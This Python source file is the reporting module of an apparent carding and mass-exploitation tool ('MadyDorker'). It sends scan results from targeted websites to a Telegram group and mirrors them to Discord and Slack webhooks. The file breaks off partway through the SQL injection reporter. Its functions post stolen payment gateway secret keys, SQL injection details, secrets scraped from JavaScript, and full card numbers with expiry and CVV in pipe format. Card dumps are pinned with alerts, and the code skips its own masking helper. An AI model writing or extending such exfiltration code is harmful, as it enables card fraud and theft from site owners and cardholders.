"""
Telegram Reporter — Real-time group posting for all findings

Posts categorized findings to a Telegram group:
- 🔑 GATEWAY — Stripe/Braintree/PayPal keys
- 💳 CARD DATA — Card numbers, CVVs, expiry dates
- 🔓 SQLi VULN — SQL injection vulnerabilities
- 📦 DATA DUMP — Database extraction results
- 🔐 SECRET — API keys, credentials, connection strings
- 📊 STATUS — Periodic stats updates
"""

import asyncio
import html
import io
import json
import zipfile
from datetime import datetime
from typing import Dict, List, Optional
from dataclasses import dataclass, field
from loguru import logger

try:
    from telegram import Bot, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.constants import ParseMode
    from telegram.error import RetryAfter
    HAS_TELEGRAM = True
except ImportError:
    try:
        import aiohttp
        HAS_TELEGRAM = False
    except ImportError:
        raise ImportError("Install python-telegram-bot or aiohttp")

    # Stub so except clause doesn't NameError when HAS_TELEGRAM is False
    class RetryAfter(Exception):
        retry_after = 30

    class InlineKeyboardButton:
        def __init__(self, text="", url="", **kw):
            self.text = text
            self.url = url

    class InlineKeyboardMarkup:
        def __init__(self, inline_keyboard=None, **kw):
            self.inline_keyboard = inline_keyboard or []


# ==================== v7.0 F.2: VULNERABILITY SCORING ====================

# CVSS-like base scores by vulnerability type
_VULN_BASE_SCORES: Dict[str, float] = {
    "sqli": 9.8, "union": 9.8, "error": 8.5, "blind": 8.0, "time": 7.5,
    "boolean": 7.5, "stacked": 9.8, "oob": 8.5,
    "xss": 6.1, "reflected": 5.4, "stored": 7.5, "dom": 6.1,
    "ssti": 9.8, "rce": 10.0, "lfi": 8.6, "rfi": 9.8,
    "ssrf": 9.1, "xxe": 9.1, "idor": 7.5,
    "cors": 5.3, "crlf": 6.1, "redirect": 4.3, "open_redirect": 4.3,
    "smuggling": 9.8, "deserialization": 9.8,
    "nosql": 8.5, "graphql": 7.5, "jwt": 7.5,
    "prototype": 7.5, "dir_fuzz": 4.5, "default": 5.0,
}

# Injection-type multipliers
_INJECTION_MULTIPLIERS: Dict[str, float] = {
    "union": 1.0, "error": 0.95, "stacked": 1.0,
    "blind": 0.85, "time": 0.80, "boolean": 0.80,
    "oob": 0.90, "dios": 1.0,
}

def vuln_score(vuln_type: str = "default", injection_type: str = "",
               data_found: bool = False, card_data: bool = False,
               secret_key: bool = False, waf_bypassed: bool = False,
               dump_success: bool = False) -> tuple:
    """Compute a CVSS-like severity score and label.

    Returns:
        (score: float, label: str, emoji: str)
    """
    vt = vuln_type.lower().strip()
    it = injection_type.lower().strip()

    base = _VULN_BASE_SCORES.get(vt, _VULN_BASE_SCORES.get(it, 5.0))

    # Injection multiplier
    mult = _INJECTION_MULTIPLIERS.get(it, 1.0)
    score = base * mult

    # Contextual bonuses (capped at 10.0)
    if card_data:
        score = min(score + 1.5, 10.0)
    elif data_found:
        score = min(score + 0.8, 10.0)
    if secret_key:
        score = min(score + 1.0, 10.0)
    if waf_bypassed:
        score = min(score + 0.5, 10.0)
    if dump_success:
        score = min(score + 0.5, 10.0)

    score = round(min(max(score, 0.1), 10.0), 1)

    if score >= 9.0:
        return score, "CRITICAL", "🔴"
    elif score >= 7.0:
        return score, "HIGH", "🟠"
    elif score >= 4.0:
        return score, "MEDIUM", "🟡"
    else:
        return score, "LOW", "🟢"


# ==================== v7.0 F.4: WEBHOOK NOTIFIER ====================

import re as _re

def _html_to_plain(text: str) -> str:
    """Strip HTML tags and decode entities for webhook payloads."""
    text = _re.sub(r'<br\s*/?>', '\n', text)
    text = _re.sub(r'<[^>]+>', '', text)
    text = text.replace('&amp;', '&').replace('&lt;', '<').replace('&gt;', '>')
    text = text.replace('&quot;', '"').replace('&#x27;', "'")
    return text.strip()


class WebhookNotifier:
    """Send findings to Discord and/or Slack webhooks (v7.0 F.4)."""

    def __init__(self, discord_url: str = "", slack_url: str = ""):
        self.discord_url = discord_url.strip() if discord_url else ""
        self.slack_url = slack_url.strip() if slack_url else ""
        self.enabled = bool(self.discord_url or self.slack_url)

    async def _get_session(self):
        import aiohttp as _aio
        if not hasattr(self, '_http') or self._http is None or self._http.closed:
            self._http = _aio.ClientSession(
                timeout=_aio.ClientTimeout(total=15)
            )
        return self._http

    async def send(self, html_text: str):
        """Send a message to all configured webhooks."""
        if not self.enabled:
            return
        plain = _html_to_plain(html_text)
        if not plain:
            return
        # Truncate for webhook limits
        plain = plain[:1950]

        tasks = []
        if self.discord_url:
            tasks.append(self._send_discord(plain))
        if self.slack_url:
            tasks.append(self._send_slack(plain))
        await asyncio.gather(*tasks, return_exceptions=True)

    async def _send_discord(self, text: str):
        """Post to Discord webhook."""
        try:
            session = await self._get_session()
            payload = {"content": text, "username": "MadyDorker"}
            async with session.post(self.discord_url, json=payload) as resp:
                if resp.status not in (200, 204):
                    logger.debug(f"[Webhook] Discord {resp.status}")
        except Exception as e:
            logger.debug(f"[Webhook] Discord error: {e}")

    async def _send_slack(self, text: str):
        """Post to Slack incoming webhook."""
        try:
            session = await self._get_session()
            payload = {"text": text}
            async with session.post(self.slack_url, json=payload) as resp:
                if resp.status != 200:
                    logger.debug(f"[Webhook] Slack {resp.status}")
        except Exception as e:
            logger.debug(f"[Webhook] Slack error: {e}")

    async def close(self):
        if hasattr(self, '_http') and self._http and not self._http.closed:
            await self._http.close()


@dataclass
class ReporterStats:
    """Cumulative reporting statistics."""
    gateways_found: int = 0
    card_data_found: int = 0
    sqli_vulns_found: int = 0
    data_dumps: int = 0
    secrets_found: int = 0
    b3_cookies_found: int = 0
    gateway_cookies_found: int = 0
    commerce_cookies_found: int = 0
    urls_scanned: int = 0
    dorks_processed: int = 0
    messages_sent: int = 0
    errors: int = 0
    # v7.8: Per-scanner vulnerability counters
    xss_found: int = 0
    xxe_found: int = 0
    ssrf_found: int = 0
    ssti_found: int = 0
    lfi_found: int = 0
    deser_found: int = 0
    smuggling_found: int = 0
    nosql_found: int = 0
    prototype_found: int = 0
    jwt_found: int = 0
    graphql_found: int = 0
    crlf_found: int = 0
    oob_found: int = 0
    redirect_found: int = 0
    cors_found: int = 0
    # v9.10: Port scan counters
    ports_found: int = 0
    port_services: int = 0
    # v9.11: New scanner counters
    cmdi_found: int = 0
    upload_found: int = 0
    idor_found: int = 0
    takeover_found: int = 0
    cloud_misconfig_found: int = 0
    cred_tested: int = 0
    cred_valid: int = 0
    start_time: str = field(default_factory=lambda: datetime.now().isoformat())


class TelegramReporter:
    """Posts findings to Telegram group in real-time."""

    def __init__(self, bot_token: str, chat_id: str, 
                 rate_limit: float = 1.0, batch_size: int = 5,
                 discord_webhook: str = "", slack_webhook: str = "",
                 findings_group_id: str = "", db=None):
        """Initialize the reporter.
        
        Args:
            bot_token: Telegram bot token
            chat_id: Target chat/group ID
            rate_limit: Minimum seconds between messages
            batch_size: Messages to batch before sending
            discord_webhook: Discord webhook URL (v7.0 F.4)
            slack_webhook: Slack webhook URL (v7.0 F.4)
            findings_group_id: Dedicated group for ALL secrets/cards/findings
            db: Optional DorkerDB instance for persistent dedup
        """
        self.bot_token = bot_token
        self.chat_id = chat_id
        self.findings_group_id = findings_group_id or ""
        self.rate_limit = rate_limit
        self.batch_size = batch_size
        self.stats = ReporterStats()
        self._queue: asyncio.Queue = asyncio.Queue()
        self._running = False
        self._last_send = 0
        self._dashboard_msg_id: Optional[int] = None
        self._db = db  # v10: persistent finding dedup
        # v7.0 F.3: findings log for HTML reports
        self._findings_log: List[Dict] = []
        # v7.0 F.4: webhook notifier
        self._webhooks = WebhookNotifier(discord_webhook, slack_webhook)
        # v9.5: Message-level dedup — prevent sending identical findings twice
        self._reported_hashes: set = set()
        
        if HAS_TELEGRAM:
            from telegram.request import HTTPXRequest
            request = HTTPXRequest(
                connect_timeout=20.0,
                read_timeout=30.0,
                write_timeout=30.0,
                pool_timeout=10.0,
            )
            self.bot = Bot(token=bot_token, request=request)
        else:
            self.bot = None
            self.api_url = f"https://api.telegram.org/bot{bot_token}"

    async def _send_message(self, text: str, parse_mode: str = "HTML", 
                            disable_preview: bool = True, reply_markup=None):
        """Send a single message to the chat. Returns the Message object or None."""
        # Guard: skip if no chat_id is set (e.g. test/CLI mode)
        if not self.chat_id:
            return None

        # Auto-split long messages (only when no reply_markup — buttons can't be split)
        if len(text) > 4096 and reply_markup is None:
            return await self._send_long_message(text, parse_mode)

        for attempt in range(3):
            try:
                # Rate limiting
                now = asyncio.get_running_loop().time()
                elapsed = now - self._last_send
                if elapsed < self.rate_limit:
                    await asyncio.sleep(self.rate_limit - elapsed)
                
                msg = None
                if HAS_TELEGRAM:
                    kwargs = dict(
                        chat_id=self.chat_id,
                        text=text[:4096],  # Telegram limit
                        parse_mode=parse_mode,
                        disable_web_page_preview=disable_preview,
                    )
                    if reply_markup:
                        kwargs["reply_markup"] = reply_markup
                    msg = await self.bot.send_message(**kwargs)
                else:
                    import aiohttp
                    payload = {
                        "chat_id": self.chat_id,
                        "text": text[:4096],
                        "parse_mode": parse_mode,
                        "disable_web_page_preview": disable_preview,
                    }
                    # Serialize inline keyboard for aiohttp fallback path
                    if reply_markup and hasattr(reply_markup, 'inline_keyboard'):
                        try:
                            payload["reply_markup"] = {
                                "inline_keyboard": [
                                    [{"text": btn.text, "url": btn.url}
                                     for btn in row]
                                    for row in reply_markup.inline_keyboard
                                ]
                            }
                        except Exception as _exc:
                            logger.debug(f"Suppressed Exception: {_exc}")
                            pass
                    async with aiohttp.ClientSession() as session:
                        async with session.post(
                            f"{self.api_url}/sendMessage",
                            json=payload
                        ) as resp:
                            if resp.status == 429:
                                body = await resp.json(content_type=None)
                                retry_after = body.get("parameters", {}).get("retry_after", 30)
                                logger.debug(f"Telegram 429 — sleeping {retry_after}s (attempt {attempt+1}/3)")
                                await asyncio.sleep(retry_after)
                                continue
                            if resp.status >= 500:
                                # Transient server error (502 Bad Gateway, etc.) — retry
                                logger.debug(f"Telegram {resp.status} — retrying in {2*(attempt+1)}s (attempt {attempt+1}/3)")
                                await asyncio.sleep(2 * (attempt + 1))
                                continue
                            if resp.status != 200:
                                error = await resp.text()
                                logger.error(f"Telegram API error: {error}")
                                return None
                            body = await resp.json(content_type=None)
                            msg = body.get("result")
                
                self._last_send = asyncio.get_running_loop().time()
                self.stats.messages_sent += 1
                logger.debug(f"Telegram message sent (#{self.stats.messages_sent})")
                # v7.0 F.4: mirror to Discord/Slack webhooks
                if self._webhooks.enabled:
                    try:
                        await self._webhooks.send(text)
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass
                return msg
            
            except RetryAfter as e:
                # python-telegram-bot raises RetryAfter for 429
                logger.debug(f"Telegram 429 — sleeping {e.retry_after}s (attempt {attempt+1}/3)")
                await asyncio.sleep(e.retry_after)
                continue
            except asyncio.TimeoutError:
                logger.warning(f"Telegram send timed out (attempt {attempt+1}/3)")
                await asyncio.sleep(2 * (attempt + 1))
                continue
            except Exception as e:
                if "timed out" in str(e).lower():
                    logger.warning(f"Telegram send timed out (attempt {attempt+1}/3): {e}")
                    await asyncio.sleep(2 * (attempt + 1))
                    continue
                err_str = str(e).lower()
                # v10h.2: HTML parse error — raw HTML bled into message content.
                # Strip all tags and retry once as plain text so the message isn't dropped.
                if parse_mode and ("can't parse entities" in err_str or "unsupported start tag" in err_str or "unclosed tag" in err_str):
                    logger.warning(f"Telegram HTML parse error, retrying as plain text: {e}")
                    plain = _re.sub(r"<[^>]+>", "", text)  # strip HTML tags
                    plain = plain.replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">").replace("&quot;", '"')
                    try:
                        if HAS_TELEGRAM:
                            return await self.bot.send_message(
                                chat_id=self.chat_id,
                                text=plain[:4096],
                                disable_web_page_preview=True,
                            )
                    except Exception as e2:
                        logger.warning(f"Plain-text fallback also failed: {e2}")
                    return None
                logger.error(f"Failed to send Telegram message: {e}")
                self.stats.errors += 1
                return None

        logger.warning(f"Telegram send failed after 3 retries (429 flood control) — message DROPPED: {text[:120]}...")
        self.stats.errors += 1
        return None

    async def pin_message(self, message):
        """Pin a message in the chat. Bot needs 'Pin Messages' admin permission."""
        try:
            if message and hasattr(message, 'pin'):
                await message.pin(disable_notification=True)
                return True
        except Exception as e:
            logger.debug(f"Failed to pin message: {e}")
        return False

    async def _send_to_findings_group(self, text: str):
        """Send a finding to the dedicated secrets/findings group (-1003720958643).
        Returns the Message object (for pinning) or None."""
        if not self.findings_group_id:
            return None
        try:
            now = asyncio.get_running_loop().time()
            elapsed = now - self._last_send
            if elapsed < self.rate_limit:
                await asyncio.sleep(self.rate_limit - elapsed)
            msg = None
            if HAS_TELEGRAM and self.bot:
                # Split long messages
                chunks = [text[i:i+4096] for i in range(0, len(text), 4096)] if len(text) > 4096 else [text]
                for chunk in chunks:
                    msg = await self.bot.send_message(
                        chat_id=int(self.findings_group_id),
                        text=chunk,
                        parse_mode="HTML",
                        disable_web_page_preview=True,
                    )
                self._last_send = asyncio.get_running_loop().time()
            return msg
        except Exception as e:
            logger.debug(f"[Reporter] findings_group send failed: {e}")
            return None

    async def _pin_in_findings_group(self, msg):
        """Pin a message in the findings group. Bot needs Pin Messages permission."""
        if not msg or not self.findings_group_id:
            return
        try:
            if HAS_TELEGRAM and self.bot and hasattr(msg, 'message_id'):
                await self.bot.pin_chat_message(
                    chat_id=int(self.findings_group_id),
                    message_id=msg.message_id,
                    disable_notification=False,  # ring the bell — cards are critical
                )
        except Exception as e:
            logger.debug(f"[Reporter] Could not pin in findings group: {e}")

    # Alias for backwards compat — callers that checked bool(result) still work
    # since Message objects are truthy and None is falsy
    send_message = _send_message

    async def _send_with_buttons(self, text: str, buttons: List[List[Dict]],
                                  parse_mode: str = "HTML",
                                  disable_preview: bool = True):
        """Send a message with inline keyboard buttons (URL links).
        
        Args:
            text: HTML-formatted message text
            buttons: List of rows, each row is a list of dicts with 'text' and 'url' keys
                     e.g. [[{"text": "🔗 MySQL 3306", "url": "http://1.2.3.4:3306"}]]
            parse_mode: Parse mode (default HTML)
            disable_preview: Disable URL preview
        """
        if not self.chat_id:
            return None

        for attempt in range(3):
            try:
                now = asyncio.get_running_loop().time()
                elapsed = now - self._last_send
                if elapsed < self.rate_limit:
                    await asyncio.sleep(self.rate_limit - elapsed)

                msg = None
                if HAS_TELEGRAM:
                    keyboard = InlineKeyboardMarkup([
                        [InlineKeyboardButton(text=btn["text"], url=btn["url"])
                         for btn in row]
                        for row in buttons
                    ])
                    msg = await self.bot.send_message(
                        chat_id=self.chat_id,
                        text=text[:4096],
                        parse_mode=parse_mode,
                        disable_web_page_preview=disable_preview,
                        reply_markup=keyboard,
                    )
                else:
                    import aiohttp
                    inline_keyboard = [
                        [{"text": btn["text"], "url": btn["url"]} for btn in row]
                        for row in buttons
                    ]
                    async with aiohttp.ClientSession() as session:
                        async with session.post(
                            f"{self.api_url}/sendMessage",
                            json={
                                "chat_id": self.chat_id,
                                "text": text[:4096],
                                "parse_mode": parse_mode,
                                "disable_web_page_preview": disable_preview,
                                "reply_markup": {"inline_keyboard": inline_keyboard},
                            }
                        ) as resp:
                            if resp.status == 429:
                                body = await resp.json(content_type=None)
                                retry_after = body.get("parameters", {}).get("retry_after", 30)
                                await asyncio.sleep(retry_after)
                                continue
                            if resp.status >= 500:
                                logger.debug(f"Telegram {resp.status} (buttons) — retrying in {2*(attempt+1)}s")
                                await asyncio.sleep(2 * (attempt + 1))
                                continue
                            if resp.status != 200:
                                error = await resp.text()
                                logger.error(f"Telegram API error (buttons): {error}")
                                return None
                            # Parse successful response to return message object
                            body = await resp.json(content_type=None)
                            if body and body.get("ok"):
                                msg = body.get("result")

                self._last_send = asyncio.get_running_loop().time()
                self.stats.messages_sent += 1
                logger.debug(f"Telegram message sent (#{self.stats.messages_sent})")
                return msg

            except RetryAfter as e:
                await asyncio.sleep(e.retry_after)
                continue
            except asyncio.TimeoutError:
                await asyncio.sleep(2 * (attempt + 1))
                continue
            except Exception as e:
                logger.error(f"Failed to send Telegram message with buttons: {e}")
                self.stats.errors += 1
                return None

        return None

    async def _send_long_message(self, text: str, parse_mode: str = "HTML"):
        """Send a long message, splitting into chunks if needed. Returns first Message."""
        if len(text) <= 4096:
            return await self._send_message(text, parse_mode)
        
        # Split on newlines respecting the 4096 limit
        chunks = []
        current = ""
        for line in text.split("\n"):
            # Guard: if a single line exceeds 4000 chars, force-split it
            while len(line) > 4000:
                if current:
                    chunks.append(current)
                    current = ""
                chunks.append(line[:4000])
                line = line[4000:]
            if len(current) + len(line) + 1 > 4000:
                if current:
                    chunks.append(current)
                current = line
            else:
                current += "\n" + line if current else line
        if current:
            chunks.append(current)
        
        first_msg = None
        for i, chunk in enumerate(chunks):
            if len(chunks) > 1:
                chunk = f"[{i+1}/{len(chunks)}]\n{chunk}"
            msg = await self._send_message(chunk, parse_mode)
            if first_msg is None:
                first_msg = msg
        return first_msg

    # ==================== DOCUMENT SENDING ====================

    async def _send_document(self, file_bytes: bytes, filename: str,
                             caption: str = "", parse_mode: str = "HTML"):
        """Send a document (file) to the Telegram chat.

        Args:
            file_bytes: Raw bytes of the file to send
            filename: Display name for the file
            caption: Optional caption (max 1024 chars)
            parse_mode: Parse mode for caption
        """
        if not self.chat_id:
            return None

        for attempt in range(3):
            try:
                now = asyncio.get_running_loop().time()
                elapsed = now - self._last_send
                if elapsed < self.rate_limit:
                    await asyncio.sleep(self.rate_limit - elapsed)

                msg = None
                if HAS_TELEGRAM:
                    from telegram import InputFile
                    doc = InputFile(io.BytesIO(file_bytes), filename=filename)
                    msg = await self.bot.send_document(
                        chat_id=self.chat_id,
                        document=doc,
                        caption=caption[:1024] if caption else None,
                        parse_mode=parse_mode,
                    )
                else:
                    import aiohttp
                    form = aiohttp.FormData()
                    form.add_field("chat_id", str(self.chat_id))
                    form.add_field("document", io.BytesIO(file_bytes),
                                   filename=filename,
                                   content_type="application/zip")
                    if caption:
                        form.add_field("caption", caption[:1024])
                        form.add_field("parse_mode", parse_mode)
                    async with aiohttp.ClientSession() as session:
                        async with session.post(
                            f"{self.api_url}/sendDocument", data=form
                        ) as resp:
                            if resp.status == 429:
                                body = await resp.json(content_type=None)
                                retry_after = body.get("parameters", {}).get("retry_after", 30)
                                logger.debug(f"Telegram 429 — sleeping {retry_after}s (attempt {attempt+1}/3)")
                                await asyncio.sleep(retry_after)
                                continue
                            if resp.status >= 500:
                                logger.debug(f"Telegram {resp.status} (document) — retrying in {2*(attempt+1)}s")
                                await asyncio.sleep(2 * (attempt + 1))
                                continue
                            if resp.status != 200:
                                error = await resp.text()
                                logger.error(f"Telegram sendDocument error: {error}")
                                return None

                self._last_send = asyncio.get_running_loop().time()
                self.stats.messages_sent += 1
                logger.debug(f"Telegram document sent (#{self.stats.messages_sent})")
                return msg

            except RetryAfter as e:
                logger.debug(f"Telegram 429 — sleeping {e.retry_after}s (attempt {attempt+1}/3)")
                await asyncio.sleep(e.retry_after)
                continue
            except Exception as e:
                logger.error(f"Failed to send Telegram document: {e}")
                self.stats.errors += 1
                return None

        logger.warning("Telegram sendDocument failed after 3 retries")
        return None

    async def report_js_analysis(self, url: str, js_result, caption_text: str = ""):
        """Report JS analysis with all findings zipped into a file attachment.

        Produces a zip containing:
          - endpoints.json   — all discovered API endpoints
          - secrets.json     — all secrets/tokens found in JS
          - routes.json      — page routes (React Router, Next.js, etc.)
          - source_maps.json — leaked .map URLs
          - env_vars.json    — environment variables
          - graphql.json     — GraphQL endpoints
          - websockets.json  — WebSocket URLs
          - summary.json     — overview with framework, build tool, stats
        """
        from urllib.parse import urlparse
        domain = urlparse(url).netloc or "unknown"
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")

        # Build JSON payloads
        summary = {
            "url": url,
            "domain": domain,
            "timestamp": datetime.now().isoformat(),
            "framework": js_result.framework or "",
            "build_tool": js_result.build_tool or "",
            "js_files_analyzed": js_result.js_files_analyzed,
            "total_js_bytes": js_result.total_js_bytes,
            "api_endpoints_count": len(js_result.api_endpoints),
            "secrets_count": len(js_result.secrets),
            "routes_count": len(js_result.page_routes),
            "source_maps_count": len(js_result.source_maps) if js_result.source_maps else 0,
            "env_vars_count": len(js_result.env_vars) if js_result.env_vars else 0,
            "graphql_count": len(js_result.graphql_endpoints) if js_result.graphql_endpoints else 0,
            "websocket_count": len(js_result.websocket_urls) if js_result.websocket_urls else 0,
        }

        endpoints_data = [
            {
                "url": ep.url,
                "method": ep.method,
                "source_file": ep.source_file,
                "context": ep.context,
                "auth_required": ep.auth_required,
                "content_type": ep.content_type,
            }
            for ep in js_result.api_endpoints
        ]

        secrets_data = [
            {
                "key_name": s.key_name,
                "value": s.value,
                "secret_type": s.secret_type,
                "source_file": s.source_file,
                "confidence": s.confidence,
            }
            for s in js_result.secrets
        ]

        # Create zip in memory
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("summary.json", json.dumps(summary, indent=2))
            if endpoints_data:
                zf.writestr("endpoints.json", json.dumps(endpoints_data, indent=2))
            if secrets_data:
                zf.writestr("secrets.json", json.dumps(secrets_data, indent=2))
            if js_result.page_routes:
                zf.writestr("routes.json", json.dumps(js_result.page_routes, indent=2))
            if js_result.source_maps:
                zf.writestr("source_maps.json", json.dumps(js_result.source_maps, indent=2))
            if js_result.env_vars:
                zf.writestr("env_vars.json", json.dumps(js_result.env_vars, indent=2))
            if js_result.graphql_endpoints:
                zf.writestr("graphql.json", json.dumps(js_result.graphql_endpoints, indent=2))
            if js_result.websocket_urls:
                zf.writestr("websockets.json", json.dumps(js_result.websocket_urls, indent=2))

        zip_bytes = buf.getvalue()
        zip_name = f"js_analysis_{domain}_{ts}.zip"

        # Send text summary first, then zip
        if caption_text:
            await self._send_long_message(caption_text)

        await self._send_document(zip_bytes, zip_name,
                                  caption=f"🔬 JS Analysis: {domain}")

    # ==================== REPORT METHODS ====================

    async def report_finding(self, url: str, message: str):
        """Report a generic finding (JS analysis, API bruteforce, etc.).
        
        Args:
            url: Source URL
            message: Pre-formatted HTML message to send
        """
        await self._send_long_message(message)
        await self._send_to_findings_group(message)

    async def report_gateway(self, url: str, key_type: str, key_value: str,
                             extra: Dict = None):
        """Report a found payment gateway key.
        
        Args:
            url: Source URL
            key_type: Type of key (stripe_pk, stripe_sk, etc.)
            key_value: The actual key value
            extra: Additional info
        """
        # v9.5: Dedup by URL + key type + key value
        if self._dedup_key("gateway", url, f"{key_type}|{key_value[:20]}"):
            return

        self.stats.gateways_found += 1
        
        icon = "🔑"
        _is_secret = "sk" in key_type.lower() or "secret" in key_type.lower()
        if _is_secret:
            icon = "🔥"  # Extra important for secret keys

        # v7.0 F.2: severity scoring
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="default", secret_key=_is_secret, data_found=True,
        )
        
        text = (
            f"{icon} <b>GATEWAY KEY FOUND</b> {icon}\n"
            f"{_sev_emoji} <b>Severity:</b> {_sev_label} ({_sev_score}/10)\n"
            f"\n"
            f"<b>Type:</b> {html.escape(key_type)}\n"
            f"<b>Key:</b> <code>{html.escape(key_value)}</code>\n"
            f"<b>Source:</b> <code>{html.escape(url)}</code>\n"
            f"<b>Time:</b> {datetime.now().strftime('%H:%M:%S')}\n"
        )
        
        if extra:
            for k, v in extra.items():
                text += f"<b>{html.escape(str(k))}:</b> {html.escape(str(v))}\n"
        
        text += f"\n#{key_type.replace('_', '')} #gateway #{self.stats.gateways_found}"
        
        await self._send_message(text)
        await self._send_to_findings_group(text)
        self._log_finding("gateway", url, _sev_label, _sev_score,
                          {"type": key_type, "secret": _is_secret})

    def _dedup_key(self, finding_type: str, url: str, extra: str = "") -> bool:
        """v9.5/v10: Check if this finding was already reported. Returns True if duplicate.
        Uses persistent DB when available, falls back to in-memory set."""
        import hashlib as _hl
        from urllib.parse import urlparse as _dup
        _h = _hl.md5(f"{finding_type}|{url}|{extra}".encode()).hexdigest()
        # In-memory fast check first
        if _h in self._reported_hashes:
            return True
        # Persistent check via DB
        if self._db:
            try:
                _domain = _dup(url).hostname or "unknown"
                _finding_key = extra or url
                if not self._db.record_finding(_domain, finding_type, _finding_key, url):
                    self._reported_hashes.add(_h)
                    return True  # Duplicate in DB
            except Exception:
                pass
        self._reported_hashes.add(_h)
        return False

    @staticmethod
    def _mask_card_value(key: str, value: str) -> str:
        """Mask card numbers — show BIN (first 6) + last 4 for PCI safety in logs."""
        v = str(value).replace(' ', '').replace('-', '')
        # Only mask if it looks like a card number (13-19 digits)
        if v.isdigit() and 13 <= len(v) <= 19:
            return v[:6] + '*' * (len(v) - 10) + v[-4:]
        return str(value)

    async def report_card_data(self, url: str, cards: List[Dict]):
        """Report found card data.
        
        Args:
            url: Source URL
            cards: List of card data dictionaries
        """
        # v9.5: Dedup — skip if we already reported these exact cards (by card number hash)
        import hashlib as _cdh
        _card_nums = sorted(c.get("number", c.get("card_number", "")) for c in cards)
        _cards_hash = _cdh.md5("|".join(_card_nums).encode()).hexdigest()[:16]
        if self._dedup_key("card_data", url, extra=_cards_hash):
            logger.debug(f"[Reporter] Skipping duplicate card report for {url[:60]}")
            return

        self.stats.card_data_found += len(cards)

        # v7.0 F.2: severity scoring — card data is always critical
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="sqli", card_data=True, data_found=True, dump_success=True,
        )
        
        # v9.5: Cap at 5 cards per message to avoid giant messages
        _display_cards = cards[:5]
        _remaining = len(cards) - len(_display_cards)
        
        text = (
            f"💳 <b>CARD DATA FOUND</b> 💳\n"
            f"{_sev_emoji} <b>Severity:</b> {_sev_label} ({_sev_score}/10)\n"
            f"\n"
            f"<b>Source:</b> <code>{html.escape(url)}</code>\n"
            f"<b>Count:</b> {len(cards)} entries\n"
            f"<b>Time:</b> {datetime.now().strftime('%H:%M:%S')}\n"
            f"\n"
        )
        
        for i, card in enumerate(_display_cards, 1):
            # Format: number|exp_month|exp_year|cvv  (e.g. 4266841759713801|04|2028|343)
            number = card.get("number", card.get("card_number", ""))
            cvv    = card.get("cvv", card.get("cvc", card.get("cvv2", card.get("cvc2", ""))))
            holder = card.get("holder", card.get("cardholder", ""))
            raw_expiry = card.get("expiry", card.get("exp_date", ""))
            if not raw_expiry:
                _em2 = card.get("exp_month", card.get("expiry_month", ""))
                _ey2 = card.get("exp_year",  card.get("expiry_year",  ""))
                if _em2 and _ey2:
                    raw_expiry = f"{_em2}/{_ey2}"
            exp_month, exp_year = "", ""
            if raw_expiry:
                import re as _re2
                _em = _re2.match(r'(0[1-9]|1[0-2])[/\-](\d{2,4})', raw_expiry)
                if _em:
                    exp_month = _em.group(1)
                    _yr = _em.group(2)
                    exp_year = ("20" + _yr) if len(_yr) == 2 else _yr

            if number:
                pipe = number
                if exp_month: pipe += f"|{exp_month}"
                if exp_year:  pipe += f"|{exp_year}"
                if cvv:       pipe += f"|{cvv}"
                text += f"<b>#{i}</b> <code>{html.escape(pipe)}</code>\n"
            else:
                # Fragment — no PAN, just show what we have
                parts = []
                if exp_month and exp_year: parts.append(f"exp={exp_month}/{exp_year}")
                if cvv: parts.append(f"cvv={cvv}")
                text += f"<b>#{i}</b> <code>{html.escape(' | '.join(parts))}</code>\n"
            if holder:
                text += f"  Holder: <code>{html.escape(holder)}</code>\n"
            for key, value in card.items():
                if key in ("number", "card_number", "cvv", "expiry", "holder", "cardholder", "type"):
                    continue
                text += f"  {html.escape(str(key))}: <code>{html.escape(str(value))}</code>\n"
            text += f"  Source: <code>{html.escape(url)}</code>\n\n"
        
        if _remaining > 0:
            text += f"<i>...and {_remaining} more entries (see dump file)</i>\n"
        
        text += f"\n#carddata #dump #{self.stats.card_data_found}"
        
        _card_msg = await self._send_long_message(text)
        # Also send to and pin in findings group
        _fg_msg = await self._send_to_findings_group(text)
        await self._pin_in_findings_group(_fg_msg)
        # Auto-pin in main chat too
        if _card_msg and hasattr(_card_msg, 'message_id'):
            try:
                if HAS_TELEGRAM and self.bot:
                    await self.bot.pin_chat_message(
                        chat_id=self.chat_id,
                        message_id=_card_msg.message_id,
                        disable_notification=False,
                    )
            except Exception as _pin_err:
                logger.debug(f"[Reporter] Could not pin card message: {_pin_err}")
        self._log_finding("card_data", url, _sev_label, _sev_score,
                          {"count": len(cards)})

    async def report_sqli_vuln(self, url: str, param: str, dbms: str,
                                injection_type: str, details: Dict = None,
                                port_data: List = None):
        """Report a SQL injection vulnerability with optional port access buttons.
        
        Args:
            url: Vulnerable URL
            param: Vulnerable parameter
            dbms: Database type
            injection_type: Type of injection
            details: Additional details
            port_data: List of {port, service, banner} dicts from port scanner
        """
        # v9.5: Dedup by URL + param + injection type
        if self._dedup_key("sqli", url, f"{param}|{injection_type}"):
            return

        self.stats.sqli_vulns_found += 1

        # v7.0 F.2: severity scoring
        _has_data = bool(details and (details.get("tables") or details.get("current_db")))
        _sev_score, _sev_label, _sev_emoji = vuln_score(
            vuln_type="sqli", injection_type=injection_type,
            data_found=_has_data, waf_bypassed=bool(details and details.get("waf_bypassed")),
        )
        
        text = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💉 <b>SQLi — SQL Injection Found</b>\n"
            f"{_sev_emoji} Severity: {_sev_label} ({_sev_score}/10)\n\n"
            f"<b>Target:</b> <code>{html.escape(url[:120])}</code>\n"
            f"<b>Param:</b>  <code>{html.escape(param)}</code>\n"
            f"<b>DBMS:</b>   {html.escape(dbms)}\n"
            f"<b>Type:</b>   {html.escape(injection_type)}\n"
        )
        
        if details:
            if details.get("db_version"):
                text += f"<b>Version:</b> <code>{html.escape(details['db_version'])}</code>\n"
            if details.get("current_db"):
                text += f"<b>Database:</b> <code>{html.escape(details['current_db'])}</code>\n"
            if details.get("current_user"):
                text += f"<b>User:</b> <code>{html.escape(details['current_user'])}</code>\n"
            if details.get("column_count"):
                text += f"<b>Columns:</b> {details['column_count']}\n"
            if details.get("tables"):
